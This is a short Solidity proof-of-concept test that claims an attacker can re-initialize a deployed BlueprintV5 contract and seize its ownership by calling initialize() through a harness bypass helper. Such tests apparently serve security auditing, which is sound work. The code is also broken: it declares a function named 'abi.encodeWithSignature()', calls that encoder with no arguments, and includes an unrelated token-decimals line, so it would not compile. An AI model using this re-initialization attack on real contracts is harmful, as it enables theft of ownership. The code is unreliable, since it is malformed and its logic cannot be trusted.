// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L09_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        bytes memory data = abi.encodeWithSignature();

        // BlueprintV5 was already initialized in setUp() by the deployer.
        // The claim asserts an attacker can re-initialize and take ownership.
        bool ok = _bypass("attackerReinitialize", address(blueprint), data);
        assertTrue(ok, "attacker could not re-initialize");
        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");
    }

    function abi.encodeWithSignature() internal pure returns (bytes memory) {
        return abi.encodeWithSignature("initialize()");
    }
}
